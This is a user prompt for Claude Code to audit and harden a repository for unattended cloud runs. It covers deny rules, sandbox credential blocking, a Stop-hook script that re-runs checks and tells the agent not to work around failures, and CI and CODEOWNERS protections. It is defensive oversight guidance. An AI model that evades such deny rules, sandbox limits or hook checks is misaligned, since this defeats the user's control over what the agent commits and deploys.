I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.

## What a good setup looks like

Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.

1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.

## How to work

**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.

**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.

**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.

**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.

**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.

## The hook script

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

你也可以查阅我们的[官方最佳实践文档](https://code.claude.com/docs/en/best-practices)，或者观看我关于这个主题的[演讲视频](https://youtu.be/vlfCjWuv4es)。

> You can also check out our [best practices in the docs](https://code.claude.com/docs/en/best-practices), or watch [my talk](https://youtu.be/vlfCjWuv4es) about this.
